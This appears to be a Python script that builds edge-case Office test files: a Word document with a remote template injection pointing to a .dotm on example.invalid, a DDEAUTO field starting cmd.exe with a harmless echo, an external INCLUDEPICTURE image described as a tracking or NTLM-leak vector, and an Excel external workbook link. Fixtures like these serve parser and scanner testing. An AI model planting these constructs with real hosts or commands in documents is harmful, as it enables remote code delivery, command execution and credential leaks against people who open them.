#!/usr/bin/env python3
# Office files that reach out or run something on open: remote template, DDE field, external image, external workbook link.
# All targets are example.invalid or a harmless `cmd /k echo`. Built from text/doc/lorem.docx and data/countryinfo.xlsx.
import zipfile
from pathlib import Path

text = Path(__file__).resolve().parent.parent
edge = text / 'edge_case'
repo = text.parent
DATE = (2013, 6, 24, 0, 0, 0)
PKG = 'http://schemas.openxmlformats.org/package/2006/relationships'
REL = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships'


def patch(source, target, edits, add=None):
    """edits: {name: function(str) -> str}; add: {name: str}."""
    with zipfile.ZipFile(source) as src:
        entries = [(info.filename, src.read(info)) for info in src.infolist()]
    names = {name for name, _ in entries}
    missing = set(edits) - names - set(add or {})
    if missing:
        raise KeyError(f'{source.name} has no {", ".join(sorted(missing))}')
    with zipfile.ZipFile(target, 'w', zipfile.ZIP_DEFLATED) as out:
        for name, data in entries + [(n, d.encode()) for n, d in (add or {}).items() if n not in names]:
            if name in edits:
                data = edits[name](data.decode()).encode()
            info = zipfile.ZipInfo(name, DATE)
            info.compress_type = zipfile.ZIP_DEFLATED
            out.writestr(info, data)


def replace_once(xml, old, new):
    if old not in xml:
        raise ValueError(f'anchor {old!r} not found')
    return xml.replace(old, new, 1)


def add_rel(xml, rel_id, rel_type, target, external=True):
    mode = ' TargetMode="External"' if external else ''
    return replace_once(xml, '</Relationships>', f'<Relationship Id="{rel_id}" Type="{REL}/{rel_type}" Target="{target}"{mode}/></Relationships>')


def insert_paragraph(xml, paragraph):
    return replace_once(xml, '<w:body>', '<w:body>' + paragraph)


docx = text / 'doc' / 'lorem.docx'

# Remote template injection: settings.xml attachedTemplate points to an external .dotm
patch(docx, edge / 'docx_remote_template_injection.docx', {
    # CT_Settings order: ... proofState, attachedTemplate, ... defaultTabStop
    'word/settings.xml': lambda x: replace_once(x, '<w:defaultTabStop', '<w:attachedTemplate r:id="rIdTemplate"/><w:defaultTabStop'),
    'word/_rels/settings.xml.rels': lambda x: add_rel(x, 'rIdTemplate', 'attachedTemplate', 'http://example.invalid/test_files/template.dotm'),
}, add={'word/_rels/settings.xml.rels': f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="{PKG}"></Relationships>'})

# DDE field: Word asks to update links, then would start cmd.exe that only echoes
dde = ('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>'
       '<w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k echo test_files DDE field" </w:instrText></w:r>'
       '<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>DDE field</w:t></w:r>'
       '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')
patch(docx, edge / 'docx_dde_field_cmd_echo.docx', {'word/document.xml': lambda x: insert_paragraph(x, dde)})

# INCLUDEPICTURE field fetching an external image (tracking pixel / NTLM leak vector)
pixel = ('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>'
         '<w:r><w:instrText xml:space="preserve"> INCLUDEPICTURE "http://example.invalid/test_files/pixel.png" \\d </w:instrText></w:r>'
         '<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>external image</w:t></w:r>'
         '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')
patch(docx, edge / 'docx_includepicture_external_image.docx', {'word/document.xml': lambda x: insert_paragraph(x, pixel)})

# External workbook link: formula refers to [1]Sheet1!A1 in http://example.invalid/test_files/book.xlsx
external_link = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
                 '<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
                 f'xmlns:r="{REL}"><externalBook r:id="rId1"><sheetNames><sheetName val="Sheet1"/></sheetNames>'
                 '<sheetDataSet><sheetData sheetId="0"><row r="1"><cell r="A1" t="str"><v>remote value</v></cell></row></sheetData></sheetDataSet>'
                 '</externalBook></externalLink>')
patch(repo / 'data' / 'countryinfo.xlsx', edge / 'xlsx_external_workbook_link.xlsx', {
    '[Content_Types].xml': lambda x: replace_once(x, '</Types>', '<Override PartName="/xl/externalLinks/externalLink1.xml" '
                                                'ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/></Types>'),
    'xl/_rels/workbook.xml.rels': lambda x: add_rel(x, 'rIdExternal1', 'externalLink', 'externalLinks/externalLink1.xml', external=False),
    'xl/workbook.xml': lambda x: replace_once(x, '</sheets>', '</sheets><externalReferences><externalReference r:id="rIdExternal1"/></externalReferences>'),
    'xl/worksheets/sheet1.xml': lambda x: replace_once(x, '</sheetData>', '<row r="20"><c r="A20" t="str"><f>[1]Sheet1!A1</f><v>remote value</v></c></row></sheetData>'),
}, add={
    'xl/externalLinks/externalLink1.xml': external_link,
    'xl/externalLinks/_rels/externalLink1.xml.rels': f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="{PKG}">'
    f'<Relationship Id="rId1" Type="{REL}/externalLinkPath" Target="http://example.invalid/test_files/book.xlsx" TargetMode="External"/></Relationships>',
})
